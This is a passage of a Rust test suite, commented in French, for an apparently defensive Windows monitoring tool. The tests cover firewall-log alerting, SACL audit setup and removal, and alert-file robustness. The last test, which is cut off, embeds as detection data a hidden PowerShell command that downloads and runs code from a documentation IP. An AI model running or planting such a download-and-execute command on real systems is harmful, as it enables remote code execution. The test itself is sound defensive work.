    std::fs::write(&f, "#Fields: date time action protocol src-ip dst-ip src-port dst-port size tcpflags tcpsyn tcpack tcpwin icmptype icmpcode info path pid
").unwrap();
    let mut lecteur = LecteurJournal::sur_fichier(f.clone());
    use std::io::Write;
    let mut o = std::fs::OpenOptions::new().append(true).open(&f).unwrap();
    for l in [
        "2026-01-01 12:00:00 ALLOW UDP 192.168.0.10 192.0.2.123 123 123 0 - - - - - - - SEND 1500",
        "2026-01-01 12:00:00 ALLOW UDP 192.0.2.123 192.168.0.10 123 123 0 - - - - - - - RECEIVE 1500",
        "2026-01-01 12:00:05 ALLOW UDP 203.0.113.9 192.168.0.10 123 123 0 - - - - - - - RECEIVE 1500",
    ] {
        writeln!(o, "{l}").unwrap();
    }
    drop(o);
    let alertes = lecteur.lire(&|_| String::new(), &ctx);
    assert_eq!(alertes.len(), 1, "{:?}", alertes.iter().map(|a| a.raisons.clone()).collect::<Vec<_>>());
    assert!(alertes[0].raisons.contains("203.0.113.9") && alertes[0].port == 123);
    let _ = std::fs::remove_dir_all(&d);
}

/// Audit des données sensibles, posé par handle (natif::poser_audit_arborescence) : SACL complétée, jamais
/// remplacée. Seules les entrées de deR4Tizer (audit explicite de Tout le monde, succès, mêmes droits) sont
/// retirées ; une règle de l'organisation ou une entrée héritée est gardée. Rien à écrire si l'audit est déjà en
/// place (sinon des rafales d'événements 4907 à chaque passage). La pose réelle (privilège SeSecurityPrivilege,
/// jonction vers un canari, entrée tierce gardée) est vérifiée par le scénario 3b.
#[test]
fn audit_donnees_sacl_completee() {
    use crate::natif::sacl_completee;
    let dossier = "AU;OINPIOSA;CC;;;WD";
    let fichier = "AU;SA;CC;;;WD";
    // Aucune SACL : l'entrée est ajoutée
    assert_eq!(sacl_completee("", dossier, false).as_deref(), Some("S:(AU;OINPIOSA;CC;;;WD)"));
    assert_eq!(sacl_completee("S:", fichier, true).as_deref(), Some("S:(AU;SA;CC;;;WD)"));
    // Déjà en place : rien à écrire
    assert_eq!(sacl_completee("S:(AU;OINPIOSA;CC;;;WD)", dossier, false), None);
    assert_eq!(sacl_completee("S:AI(AU;IDSA;CC;;;WD)", fichier, true), None, "fichier : entrée héritée du dossier");
    assert!(sacl_completee("S:AI(AU;IDOINPIOSA;CC;;;WD)", dossier, false).is_some(), "dossier : l'entrée héritée ne suffit pas");
    // Entrée tierce (règle de l'organisation) gardée, la nôtre ajoutée
    assert_eq!(sacl_completee("S:(AU;SAFA;FA;;;BA)", dossier, false).as_deref(), Some("S:(AU;SAFA;FA;;;BA)(AU;OINPIOSA;CC;;;WD)"));
    assert_eq!(sacl_completee("S:(AU;SAFA;FA;;;BA)(AU;OINPIOSA;CC;;;WD)", dossier, false), None, "tierce et nôtre : rien à écrire");
    // Autre audit de Tout le monde, mais pas le nôtre (échecs, autres droits) : gardé
    assert_eq!(sacl_completee("S:(AU;FA;CC;;;WD)(AU;SA;FA;;;WD)", fichier, true).as_deref(), Some("S:(AU;FA;CC;;;WD)(AU;SA;FA;;;WD)(AU;SA;CC;;;WD)"));
    // Notre ancienne entrée (autres drapeaux d'héritage) remplacée, drapeaux de contrôle et entrées héritées gardés
    assert_eq!(sacl_completee("S:AI(AU;OICIIOSA;CC;;;WD)(AU;IDSAFA;FA;;;BA)", dossier, false).as_deref(),
        Some("S:AI(AU;IDSAFA;FA;;;BA)(AU;OINPIOSA;CC;;;WD)"));
    // Doublon de la nôtre : un seul exemplaire gardé
    assert_eq!(sacl_completee("S:(AU;OINPIOSA;CC;;;WD)(AU;OICIIOSA;CC;;;WD)", dossier, false).as_deref(), Some("S:(AU;OINPIOSA;CC;;;WD)"));
    // Idempotent : le résultat complété ne demande plus rien
    let r = sacl_completee("S:(AU;SAFA;FA;;;BA)", fichier, true).unwrap();
    assert_eq!(sacl_completee(&r, fichier, true), None);
    // Lecture : un descripteur sans SACL (la plupart des fichiers) donne une SACL vide, pas « illisible » ; sans quoi
    // l'audit n'était jamais posé sur ces fichiers (constaté par le scénario 3b en Windows Sandbox)
    use crate::natif::texte_sacl_de_sddl;
    assert_eq!(texte_sacl_de_sddl("O:BAG:BAD:(A;;FA;;;BA)").as_deref(), Some(""));
    let vide = texte_sacl_de_sddl("O:BAG:BAD:(A;;FA;;;BA)").unwrap();
    assert_eq!(sacl_completee(&vide, fichier, true).as_deref(), Some("S:(AU;SA;CC;;;WD)"));
    assert_eq!(texte_sacl_de_sddl("O:BAS:(AU;SAFA;FA;;;BA)").as_deref(), Some("S:(AU;SAFA;FA;;;BA)"));
    // SACL présente mais nulle : vide aussi (sa forme texte « S:NO_ACCESS_CONTROL » donnerait un SDDL invalide)
    assert_eq!(texte_sacl_de_sddl("O:BAS:NO_ACCESS_CONTROL").as_deref(), Some(""));
}

/// Décision pure (prérelecture de #302) : suite du test élevé d'audit selon la pose. Ok(true) continuer (pose faite),
/// Ok(false) s'arrêter en le disant (pose refusée hors CI : session non élevée d'un poste de travail), Err en CI quand la
/// pose est refusée (le job windows est administrateur : un « ok » sans exécution n'y prouverait rien, et cargo masque la
/// sortie des tests réussis)
fn suite_audit_eleve(en_ci: bool, refus: Option<&str>) -> Result<bool, String> {
    match (en_ci, refus) {
        (_, None) => Ok(true),
        (false, Some(_)) => Ok(false),
        (true, Some(r)) => Err(format!("a64_audit_herite : en CI, la pose de l'audit est refusée ({r}) ; le test élevé ne peut pas s'exécuter")),
    }
}

/// Prérelecture de #302 : en CI (GITHUB_ACTIONS), le test élevé d'audit échoue si la pose est refusée
#[test]
fn a64_audit_eleve_en_ci_sans_privilege_echoue() {
    assert_eq!(suite_audit_eleve(false, None), Ok(true));
    assert_eq!(suite_audit_eleve(true, None), Ok(true));
    assert_eq!(suite_audit_eleve(false, Some("privilège absent")), Ok(false), "hors CI : dit et sauté");
    assert!(suite_audit_eleve(true, Some("privilège absent")).is_err_and(|m| m.contains("privilège absent")), "en CI : échec, pas un saut");
    let t = include_str!("tests.rs").replace("\r\n", "\n");
    assert!(t.contains("let en_ci = std::env::var_os(\"GITHUB_ACTIONS\").is_some();\n    for recursif in [false, true] {")
        && t.contains("match suite_audit_eleve(en_ci, pose.as_ref().err().map(String::as_str)) {"), "branchée dans le test élevé");
}

/// Audit du 2026-11-23, A-6-4, instruction de la CI de #302 (run 45294613655 : fichier créé après la pose dans le dossier
/// témoin, SACL vide) : sur un vrai dossier, la pose par handle (poser_audit_arborescence) donne-t-elle aux fichiers créés
/// ENSUITE la copie héritée de notre entrée ? Sinon la détection de vol de données ne verrait pas les fichiers créés après
/// la pose. Puis le retrait (retirer_audit_arborescence) les enlève toutes. Exige SeSecurityPrivilege (session élevée :
/// CI, VM, Windows Sandbox) ; sans lui, le test le dit et s'arrête (non exécuté, pas réussi)
#[test]
fn a64_audit_herite_par_les_fichiers_crees_apres_la_pose_puis_retire() {
    use crate::natif::{poser_audit_arborescence, retirer_audit_arborescence, sacl_de_chemin, texte_sacl_de_sddl};
    let en_ci = std::env::var_os("GITHUB_ACTIONS").is_some();
    for recursif in [false, true] {
        let d = dossier_test(&format!("a64-heritage-{recursif}"));
        let e = crate::vol_donnees::entrees_audit(recursif);
        std::fs::write(d.join("avant.txt"), b"a").unwrap();
        let pose = poser_audit_arborescence(&d, e.dossier, e.fichier, recursif, 1000);
        // Prérelecture de #302 : en CI, une pose refusée fait échouer le test (un saut y rendrait « ok » sans preuve)
        match suite_audit_eleve(en_ci, pose.as_ref().err().map(String::as_str)) {
            Ok(true) => {}
            Ok(false) => {
                eprintln!("NON EXÉCUTÉ (récursif {recursif}) : pose impossible sans élévation ({})", pose.err().unwrap_or_default());
                let _ = std::fs::remove_dir_all(&d);
                return;
            }
            Err(m) => {
                let _ = std::fs::remove_dir_all(&d);
                panic!("{m}");
            }
        }
        // Créés après la pose, par le chemin, comme le ferait un navigateur
        std::fs::write(d.join("apres.txt"), b"b").unwrap();
        std::fs::create_dir(d.join("sous")).unwrap();
        std::fs::write(d.join("sous").join("apres.txt"), b"c").unwrap();
        let lire = |p: &std::path::Path, dossier: bool| sacl_de_chemin(p, dossier).unwrap_or_else(|x| format!("illisible : {x}"));
        let (sd, sa, sv) = (lire(&d, true), lire(&d.join("apres.txt"), false), lire(&d.join("avant.txt"), false));
        let (ss, ssa) = (lire(&d.join("sous"), true), lire(&d.join("sous").join("apres.txt"), false));
        eprintln!("récursif {recursif} : dossier {sd} | avant.txt {sv} | apres.txt {sa} | sous {ss} | sous\\apres.txt {ssa}");
        // Constaté en Windows Sandbox (2026-11-24) : la SACL posée par SetKernelObjectSecurity ne porte pas « AI », et
        // Windows recopie alors l'entrée héritable sur un nouveau fichier SANS le drapeau « ID » (« (AU;SA;CC;;;WD) ») :
        // la copie héritée a la forme de notre entrée explicite de fichier. Les deux formes valent copie
        let entree = |sddl: &str| texte_sacl_de_sddl(&format!("O:BA{sddl}")).unwrap().trim_start_matches("S:").trim_start_matches('(').trim_end_matches(')').to_string();
        let (copie, explicite) = (entree(e.copie_fichier), entree(e.fichier));
        let porte = |s: &str| crate::natif::sacl_sans_entrees(s, &[explicite.as_str()], &[copie.as_str()]).is_some();
        assert!(porte(&sa), "fichier créé après la pose sans copie héritée : {sa} (dossier : {sd})");
        assert_eq!(porte(&ssa), recursif, "sous-dossier : copie héritée seulement pour une cible récursive : {ssa}");
        // Retrait : plus aucune entrée de Tout le monde, nulle part
        let b = retirer_audit_arborescence(&d, &e, recursif, 1000).unwrap();
        eprintln!("retrait (récursif {recursif}) : {b:?}");
        // Le sous-dossier créé après la pose compris : Windows lui donne « (AU;OICISA;CC;;;WD) » (sans « ID », constaté en
        // Windows Sandbox le 2026-11-24), qui restait après le premier retrait
        for (p, dossier) in [(d.clone(), true), (d.join("avant.txt"), false), (d.join("apres.txt"), false), (d.join("sous"), true), (d.join("sous").join("apres.txt"), false)] {
            let s = lire(&p, dossier);
            assert!(!s.contains(";;;WD)"), "{} : entrée de Tout le monde restée : {s}", p.display());
        }
        let _ = std::fs::remove_dir_all(&d);
    }
}

/// Audit du 2026-11-23, A-6-4 : la désinstallation retire l'audit de lecture posé dans les profils. Seules partent les
/// entrées identiques aux nôtres (drapeaux comparés en ensemble, quel que soit leur ordre) ; leurs copies héritées ne
/// partent que si le parent n'en transmet plus ; règle de l'organisation, autre audit de Tout le monde, étiquette
/// d'intégrité et entrée héritée d'un autre parent restent. Le retrait réel (privilège, handle, jonction) se vérifie
/// dans le scénario 3b (CI) et en VM
#[test]
fn a64_retrait_audit_seulement_nos_entrees() {
    use crate::natif::{sacl_sans_entrees as sans, sacl_transmet_audit as transmet, texte_sacl_de_sddl};
    let (dossier, fichier) = ("AU;OINPIOSA;CC;;;WD", "AU;SA;CC;;;WD");
    let (copie_f, copie_d) = ("AU;IDSA;CC;;;WD", "AU;OICIIDSA;CC;;;WD");
    // Rien des nôtres : rien à écrire
    assert_eq!(sans("", &[dossier], &[]), None);
    assert_eq!(sans("S:(AU;SAFA;FA;;;BA)", &[dossier], &[copie_f]), None);
    // Notre entrée seule : SACL vide, drapeaux de contrôle gardés
    assert_eq!(sans("S:(AU;OINPIOSA;CC;;;WD)", &[dossier], &[]).as_deref(), Some("S:"));
    assert_eq!(sans("S:AI(AU;OINPIOSA;CC;;;WD)", &[dossier], &[]).as_deref(), Some("S:AI"));
    // Ordre des drapeaux sans effet (Windows peut écrire « IOOINPSA »)
    assert_eq!(sans("S:(AU;IOOINPSA;CC;;;WD)", &[dossier], &[]).as_deref(), Some("S:"));
    // Tierces gardées : organisation (Administrateurs, échecs), Tout le monde en échec, autres droits, étiquette d'intégrité
    let tierces = "(AU;SAFA;FA;;;BA)(AU;FA;CC;;;WD)(AU;SA;FA;;;WD)(AU;OICIIOSA;CC;;;WD)(ML;;NW;;;LW)";
    assert_eq!(sans(&format!("S:{tierces}(AU;SA;CC;;;WD)"), &[fichier], &[]).as_deref(), Some(format!("S:{tierces}").as_str()));
    // Copie héritée : retirée seulement quand elle est passée (parent qui n'en transmet plus)
    assert_eq!(sans("S:AI(AU;IDSA;CC;;;WD)", &[fichier], &[]), None, "parent qui transmet encore : copie gardée");
    assert_eq!(sans("S:AI(AU;IDSA;CC;;;WD)(AU;IDSAFA;FA;;;BA)", &[fichier], &[copie_f]).as_deref(), Some("S:AI(AU;IDSAFA;FA;;;BA)"));
    assert_eq!(sans("S:AI(AU;OICIIDSA;CC;;;WD)(AU;OICIIOSA;CC;;;WD)", &["AU;OICIIOSA;CC;;;WD"], &[copie_d]).as_deref(), Some("S:AI"), "sous-dossier d'une cible récursive");
    assert_eq!(sans("S:AI(AU;OICIIDSA;CC;;;WD)(AU;OICIIOSA;CC;;;WD)", &[dossier], &[copie_d]).as_deref(), Some("S:AI(AU;OICIIOSA;CC;;;WD)"), "autre forme que la nôtre : gardée");
    // Copie héritée qui n'est pas la nôtre (autres drapeaux, autre SID) : gardée
    assert_eq!(sans("S:AI(AU;IDSAFA;CC;;;WD)(AU;IDSA;CC;;;BU)", &[fichier], &[copie_f]), None);
    // Entrée de forme inattendue : jamais prise pour la nôtre, gardée telle quelle
    assert_eq!(sans("S:(AU;S;CC;;;WD)(AU;SA;CC;;WD)", &[fichier], &[]), None);
    // S301-04 : entrée conditionnelle (XU) ou attribut de ressource (RA) : la SACL n'est jamais reconstruite, la nôtre
    // reste (l'élément est compté comme écarté par retirer_sacl)
    use crate::natif::sacl_simple;
    let xu = "S:(AU;SA;CC;;;WD)(XU;SA;FA;;;WD;(@User.Projet == \"x\"))";
    let ra = "S:(AU;SA;CC;;;WD)(RA;CI;;;;S-1-1-0;(\"Secrecy\",TU,0x0,3))";
    for t in [xu, ra, "S:(XU;SA;FA;;;WD;(Member_of {SID(BA)}))(AU;SA;CC;;;WD)", "S:(AU;SA;CC;;;WD", "S:AU;SA;CC;;;WD)"] {
        assert!(!sacl_simple(t), "{t}");
        assert_eq!(sans(t, &[fichier], &[]), None, "{t}");
    }
    for t in ["", "S:", "S:AI", "S:AI(AU;IDSA;CC;;;WD)(ML;;NW;;;LW)(AU;SAFA;FA;;;BA)"] {
        assert!(sacl_simple(t), "{t}");
    }
    assert!(include_str!("natif.rs").replace("\r\n", "\n").contains("    if !sacl_simple(&actuelle) {\n        return Err("), "retirer_sacl : élément écarté, rien d'écrit");
    // Résultat relu par Windows : SDDL valide (SACL vide comprise)
    for s in ["S:", "S:AI", "S:AI(AU;IDSAFA;FA;;;BA)"] {
        assert!(texte_sacl_de_sddl(&format!("O:BA{s}")).is_some(), "{s}");
    }
    // Transmission aux fichiers : entrée « OI » de Tout le monde en succès avec nos droits, explicite ou héritée
    assert!(transmet("S:(AU;OINPIOSA;CC;;;WD)", "CC"));
    assert!(transmet("S:AI(AU;OICIIDSA;CC;;;WD)", "CC"), "héritée d'un parent plus haut");
    assert!(!transmet("S:", "CC"));
    assert!(!transmet("S:(AU;SA;CC;;;WD)(AU;OICIIOSAFA;FA;;;BA)(AU;OIFA;CC;;;WD)", "CC"), "sans OI, autre SID, échecs seuls");
    // Copie SANS « ID » sur un sous-dossier créé après la pose d'une cible récursive (parent sans « AI », constaté en
    // Windows Sandbox le 2026-11-24) : retirée quand le parent n'en transmet plus, gardée sinon
    let e = crate::vol_donnees::entrees_audit(true);
    let n = |s: &str| texte_sacl_de_sddl(&format!("O:BA{s}")).unwrap().trim_start_matches("S:").trim_start_matches('(').trim_end_matches(')').to_string();
    let copies_d: Vec<String> = [e.copie_dossier, e.copie_dossier_sans_id].iter().map(|s| n(s)).collect();
    let copies_d: Vec<&str> = copies_d.iter().map(String::as_str).collect();
    assert_eq!(n(e.copie_dossier_sans_id), "AU;OICISA;CC;;;WD");
    assert_eq!(sans("S:(AU;OICISA;CC;;;WD)", &[n(e.dossier).as_str()], &copies_d).as_deref(), Some("S:"));
    assert_eq!(sans("S:(AU;OICISA;CC;;;WD)", &[n(e.dossier).as_str()], &[]), None, "parent qui transmet encore : gardée");
    // Les entrées passées au retrait sont celles de la pose ; elles se lisent comme Windows les écrit
    for recursif in [false, true] {
        let e = crate::vol_donnees::entrees_audit(recursif);
        for s in [e.dossier, e.fichier, e.copie_dossier, e.copie_fichier] {
            assert!(texte_sacl_de_sddl(&format!("O:BA{s}")).is_some_and(|t| t.starts_with("S:") && t.len() > 2), "{s}");
        }
    }
    let v = include_str!("vol_donnees.rs").replace("\r\n", "\n");
    assert!(v.contains("let e = entrees_audit(c.recursif);\n        match crate::natif::poser_audit_arborescence(Path::new(&d), e.dossier, e.fichier,"));
    assert!(v.contains("crate::natif::retirer_audit_arborescence(Path::new(&d), &entrees_audit(c.recursif), c.recursif, MAXIMUM_PAR_DOSSIER)"));
    // Câblage : retiré par --nettoyer (désinstallation, jamais à la mise à niveau), dit dans le compte rendu
    let m = include_str!("moniteur.rs").replace("\r\n", "\n");
    let net = &m[m.find("pub fn nettoyer() {").unwrap()..];
    let net = &net[..net.find("\n}\n").unwrap()];
    let (retrait, cr) = (net.find("let audit = crate::vol_donnees::retirer_audit();").unwrap(), net.find("compte_rendu_nettoyage(&texte);").unwrap());
    assert!(retrait < cr && net.contains("let texte = format!(\"{texte}\\r\\n{audit}\");"));
    // Compte rendu : un échec ou un élément écarté se dit
    use crate::vol_donnees::texte_retrait_audit as t;
    assert!(!t(2, 10, 0, 0).contains("échec"));
    let x = t(2, 10, 1, 3);
    assert!(x.contains("1 dossier(s) en échec") && x.contains("3 élément(s) écarté(s)") && x.contains("peut rester"), "{x}");
}

/// Le script d'installation lancé par la commande de production s'exécute vraiment. Avec DETACHED_PROCESS, Windows
/// PowerShell 5.1 sortait avec le code 0 sans rien exécuter : aucune mise à jour n'était installée et aucun retour
/// arrière n'avait lieu (scénario 3c en Windows Sandbox). Témoin : la même commande détachée n'écrit rien.
#[test]
fn script_installation_lance_s_execute() {
    use crate::maj::commande_script;
    use std::os::windows::process::CommandExt;
    let d = dossier_test("script-lance");
    let (marque, temoin) = (d.join("marque.txt"), d.join("temoin.txt"));
    let ecrire = |f: &std::path::Path| format!("Set-Content -LiteralPath '{}' -Value ok", f.display());
    let code = commande_script(&ecrire(&marque)).spawn().unwrap().wait().unwrap();
    assert!(code.success() && marque.exists(), "le script lancé par commande_script ne s'est pas exécuté");
    let code = commande_script(&ecrire(&temoin)).creation_flags(0x0800_0000 | 0x0000_0008).spawn().unwrap().wait().unwrap();
    assert!(code.success() && !temoin.exists(), "témoin : PowerShell détaché a exécuté la commande (comportement à revoir)");
    let _ = std::fs::remove_dir_all(&d);
}

/// Arrêt du service : ses enfants curl.exe sont terminés (sinon ils gardaient ouvert un fichier du dossier de données
/// et la désinstallation le laissait). Décision : enfants directs seulement, par nom sans casse. Réel : un enfant lancé
/// par ce processus de test est bien terminé, un processus d'un autre parent ne l'est pas.
#[test]
fn arret_termine_les_enfants_nommes() {
    use crate::natif::{enfants_nommes, terminer_enfants, InfoListe};
    let mut l = std::collections::HashMap::new();
    l.insert(10, InfoListe { nom: "deR4TizerSvc".into(), parent: 1 });
    l.insert(11, InfoListe { nom: "curl".into(), parent: 10 });
    l.insert(12, InfoListe { nom: "CURL".into(), parent: 10 });
    l.insert(13, InfoListe { nom: "powershell".into(), parent: 10 });
    l.insert(14, InfoListe { nom: "curl".into(), parent: 99 });
    assert_eq!(enfants_nommes(&l, 10, &["curl"]), vec![11, 12], "curl, sans casse ; ni powershell ni le curl d'un autre parent");
    assert!(enfants_nommes(&l, 10, &["deR4TizerSvc"]).is_empty(), "jamais le parent lui-même");
    // Réel : ping.exe lancé par ce processus (30 s), terminé tout de suite
    let mut enfant = std::process::Command::new("ping.exe").args(["-n", "30", "127.0.0.1"])
        .stdout(std::process::Stdio::null()).spawn().unwrap();
    std::thread::sleep(std::time::Duration::from_millis(300));
    let debut = std::time::Instant::now();
    assert!(terminer_enfants(&["ping"]) >= 1, "enfant ping.exe non terminé");
    let code = enfant.wait().unwrap();
    assert!(!code.success() && debut.elapsed() < std::time::Duration::from_secs(5), "ping.exe a continué ({code:?})");
}

/// Exposition : un paquet UDP BLOQUÉ qui répond à un flux du poste n'est pas une exposition (réponses d'un flux QUIC
/// sortant bloquées pendant une reconfiguration du réseau ; paquet du serveur d'un VPN au milieu de paquets
/// acceptés). Flux appris d'un envoi du poste ou d'une réponse acceptée vers un port dynamique. Un paquet bloqué
/// d'une source avec laquelle le poste n'a rien échangé, ou d'un autre port de cette source, reste une alerte.
/// Lignes synthétiques (adresses de documentation, RFC 5737).
#[test]
fn exposition_paquet_bloque_reponse_a_un_flux() {
    use crate::parefeu::{ContexteExposition, LecteurJournal};
    let ctx = ContexteExposition { ecoute_tcp: Default::default(), udp_dynamique: (49152, 65535), pid_service: 4000, propres: Default::default() };
    let d = dossier_test("exposition-bloques");
    let f = d.join("pfirewall.log");
    std::fs::write(&f, "#Fields: date time action protocol src-ip dst-ip src-port dst-port size tcpflags tcpsyn tcpack tcpwin icmptype icmpcode info path pid\n").unwrap();
    let mut lecteur = LecteurJournal::sur_fichier(f.clone());
    use std::io::Write;
    let mut o = std::fs::OpenOptions::new().append(true).open(&f).unwrap();
    for l in [
        // Flux QUIC sortant, puis réponses bloquées
        "2026-01-01 10:00:00 ALLOW UDP 192.168.0.10 198.51.100.30 50010 443 0 - - - - - - - SEND 5000",
        "2026-01-01 10:00:02 DROP UDP 198.51.100.30 192.168.0.10 443 50010 56 - - - - - - - RECEIVE 5000",
        "2026-01-01 10:00:03 DROP UDP 198.51.100.30 192.168.0.10 443 50010 1039 - - - - - - - RECEIVE 5000",
        // Serveur d'un VPN : réponse acceptée vers un port dynamique, puis un paquet bloqué du même flux
        "2026-01-01 10:00:04 ALLOW UDP 203.0.113.40 192.168.0.10 51820 50020 0 - - - - - - - RECEIVE 5100",
        "2026-01-01 10:00:05 DROP UDP 203.0.113.40 192.168.0.10 51820 50020 176 - - - - - - - RECEIVE 5100",
        // Témoins, chacun sur son propre port local (clé d'alerte distincte de celle des réponses) : source inconnue ;
        // même source, autre port distant ; ligne acceptée de la socket de capture du service (PID 4000), qui ne doit
        // pas masquer le paquet bloqué qui la suit
        "2026-01-01 10:00:06 DROP UDP 192.0.2.99 192.168.0.10 5000 50030 60 - - - - - - - RECEIVE 0",
        "2026-01-01 10:00:07 DROP UDP 198.51.100.30 192.168.0.10 9999 50011 60 - - - - - - - RECEIVE 0",
        "2026-01-01 10:00:08 ALLOW UDP 192.0.2.77 192.168.0.10 6000 50040 0 - - - - - - - RECEIVE 4000",
        "2026-01-01 10:00:09 DROP UDP 192.0.2.77 192.168.0.10 6000 50040 60 - - - - - - - RECEIVE 0",
    ] {
        writeln!(o, "{l}").unwrap();
    }
    drop(o);
    let alertes = lecteur.lire(&|_| String::new(), &ctx);
    let raisons: Vec<String> = alertes.iter().map(|a| a.raisons.clone()).collect();
    assert_eq!(alertes.len(), 3, "{raisons:?}");
    assert!(alertes.iter().any(|a| a.raisons.contains("192.0.2.99") && a.port == 50030), "{raisons:?}");
    assert!(alertes.iter().any(|a| a.raisons.contains("198.51.100.30") && a.port == 50011), "{raisons:?}");
    assert!(alertes.iter().any(|a| a.raisons.contains("192.0.2.77") && a.port == 50040), "{raisons:?}");
    assert!(!alertes.iter().any(|a| a.port == 50010), "réponses du flux QUIC sortant : {raisons:?}");
    assert!(!raisons.iter().any(|r| r.contains("203.0.113.40")), "{raisons:?}");
    let _ = std::fs::remove_dir_all(&d);
}

/// Phase 3.1 (docs/detection/modele-evenement.md) : un alertes.json au format d'avant la phase 3 se relit champ par
/// champ, avec le modèle 0 ; les champs Regle et Collecte vides ne sont pas écrits
#[test]
fn phase3_alerte_ancienne_relue_sans_perte() {
    use crate::commun::lire_alertes_texte;
    let ancien = r#"[{"Id":"a1","Heure":"2026-10-20 10:00:00","Niveau":"Alerte","Score":3,"Processus":"x","Chemin":"C:\\x.exe",
        "Destination":"203.0.113.9","Ip":"203.0.113.9","NomDns":null,"Port":443,"Raisons":"r","Pid":42,"Mitre":"T1071","Conseil":"c"}]"#;
    let (a, ecartees) = lire_alertes_texte(ancien).expect("tableau lisible");
    assert_eq!(ecartees, 0);
    assert_eq!(a.len(), 1);
    let x = &a[0];
    assert!(x.id == "a1" && x.niveau == "Alerte" && x.score == 3 && x.port == 443 && x.pid == Some(42) && x.mitre == "T1071");
    assert_eq!(x.modele, 0, "une alerte relue garde son modèle d'origine");
    let json = serde_json::to_string(&a[0]).unwrap();
    assert!(json.contains("\"Modele\":0") && !json.contains("\"Regle\"") && !json.contains("\"Collecte\""), "{json}");
}

/// Phase 3.1 : une seule alerte illisible ne fait plus perdre tout l'historique (avant : lire rendait None, puis le
/// premier ajout réécrivait un fichier vide)
#[test]
fn phase3_une_alerte_mal_formee_ne_fait_pas_perdre_les_autres() {
    use crate::commun::{lire_alertes_texte, Alerte};
    let mut v: Vec<serde_json::Value> = (0..999).map(|i| serde_json::json!({ "Id": format!("a{i}"), "Niveau": "Info", "Score": 0 })).collect();
    v.insert(500, serde_json::json!({ "Id": "mauvaise", "Score": "pas un nombre" }));
    let texte = serde_json::to_string(&v).unwrap();
    assert!(serde_json::from_str::<Vec<Alerte>>(&texte).is_err(), "témoin : la lecture d'un bloc échoue");
    let (a, ecartees) = lire_alertes_texte(&texte).expect("tableau lisible");
    assert_eq!((a.len(), ecartees), (999, 1));
    assert!(a.iter().all(|x| x.id != "mauvaise"));
    // Texte qui n'est pas un tableau : illisible (le fichier sera mis de côté, jamais écrasé)
    assert!(lire_alertes_texte("{\"Id\":\"a\"}").is_none());
    assert!(lire_alertes_texte("pas du json").is_none());
    crate::tests::torturer_texte(&texte[..400.min(texte.len())], &mut |t| { let _ = lire_alertes_texte(t); });
}

/// Relecture de #72 : ordre des contrôles d'alertes.json ; un fichier refusé n'est jamais déplacé, même trop grand (D4) ;
/// un contenu qui n'est pas de l'UTF-8 est mis de côté, pas laissé à l'écrasement (D5) ; des éléments écartés gardent
/// une copie (décision « Lire » avec un nombre)
#[test]
fn phase3_decision_alertes() {
    use crate::commun::{decision_alertes, DecisionAlertes, TAILLE_MAX_ALERTES};
    let refuse = |d: DecisionAlertes| matches!(d, DecisionAlertes::Rien);
    let de_cote = |d: DecisionAlertes, r: &str| matches!(d, DecisionAlertes::MettreDeCote(x) if x == r);
    assert!(refuse(decision_alertes(false, TAILLE_MAX_ALERTES + 1, None)), "fichier refusé mais trop grand : déplacé");
    assert!(refuse(decision_alertes(false, 10, Some(b"[]"))), "fichier refusé : lu");
    assert!(de_cote(decision_alertes(true, TAILLE_MAX_ALERTES + 1, None), "trop-grand"));
    assert!(de_cote(decision_alertes(true, 4, Some(&[0x5b, 0xff, 0xfe, 0x5d])), "illisible"), "non UTF-8 : laissé à l'écrasement");
    assert!(de_cote(decision_alertes(true, 6, Some(b"{\"a\":1}")), "illisible"));
    assert!(refuse(decision_alertes(true, 10, None)), "lecture impossible : rien de déplacé");
    match decision_alertes(true, 40, Some(br#"[{"Id":"a"},{"Score":"x"}]"#)) {
        DecisionAlertes::Lire(a, n) => assert_eq!((a.len(), n), (1, 1)),
        _ => panic!("lecture partielle"),
    }
    let source = include_str!("api.rs");
    assert!(source.contains("commun::lire_alertes_sans_effet()") && !source.contains(concat!("commun::lire(\"alertes", ".json\")")), "API en tout ou rien");
}

/// Audit de sécurité de #72, S72-01 : une alerte aux champs hostiles (valeur Run d'1 Mo de caractères de contrôle) est
/// bornée ; 1000 alertes bornées tiennent sous TAILLE_MAX_ALERTES ; bornage et écriture retenue posés dans le moniteur
#[test]
fn phase3_alerte_bornee() {
    use crate::commun::{borner_alerte, Alerte, MAX_RAISONS_ALERTE, TAILLE_MAX_ALERTES};
    let hostile: String = std::iter::repeat_n('\u{1}', 524_287).collect();
    let mut a = Alerte { raisons: hostile.clone(), chemin: hostile.clone(), parent: hostile.clone(), processus: hostile.clone(),
        destination: hostile.clone(), ip: Some(hostile.clone()), nom_dns: Some("\u{10FFFF}".repeat(600_000)), ..Default::default() };
    borner_alerte(&mut a);
    let octets = serde_json::to_vec(&a).unwrap().len();
    assert!(octets < 16 * 1024, "alerte bornée de {octets} octets");
    assert!(octets * 1000 < TAILLE_MAX_ALERTES as usize);
    assert_eq!(a.raisons.chars().count(), MAX_RAISONS_ALERTE + 3, "500 premiers, « … », 500 derniers");
    assert!(!a.raisons.chars().any(|c| c.is_control()));
    // Alerte ordinaire inchangée
    let mut b = Alerte { raisons: "connexion vers 203.0.113.9".into(), chemin: r"C:\x.exe".into(), ..Default::default() };
    borner_alerte(&mut b);
    assert!(b.raisons == "connexion vers 203.0.113.9" && b.chemin == r"C:\x.exe");
    let source = include_str!("moniteur.rs");
    let debut = source.find("fn ajouter_alerte_brute").unwrap();
    let corps = &source[debut..debut + 1200];
    let (b, f) = (corps.find("commun::borner_alerte(&mut a)").expect("bornage absent"), corps.find("apprentissage::filtrer(&mut a)").expect("filtrer"));
    assert!(corps.find("mitre::enrichir(&mut a)").unwrap() < b && f < b, "bornage avant les décisions sur le texte entier (S72-06)");
    let e = source.find("fn ecrire_alertes").unwrap();
    assert!(source[e..e + 600].contains("commun::ecriture_alertes_permise()"), "écriture d'alertes.json non retenue");
}

/// Audit de sécurité de #72, S72-06 : une persistance malveillante rallongée (motif après 1100 espaces) garde son signal
/// fort et sa technique MITRE, décidés sur le texte entier ; le bornage garde la remarque finale visible
#[test]
fn phase3_bornage_garde_la_conclusion() {
    use crate::commun::{borner_alerte, Alerte};
    let commande = format!("powershell.exe{}-w hidden -c iex (New-Object Net.WebClient).DownloadString('http://203.0.113.5/a')", " ".repeat(1100));
    let remarque = crate::processus::suspicion(&commande).expect("motif PowerShell");
    let mut a = Alerte { regle: "PER-001".into(), mitre: "T1547.001".into(), niveau: "Alerte".into(), score: 3, raisons: format!("NOUVEAU démarrage automatique : {commande} [{remarque}]"), ..Default::default() };
    crate::mitre::enrichir(&mut a);
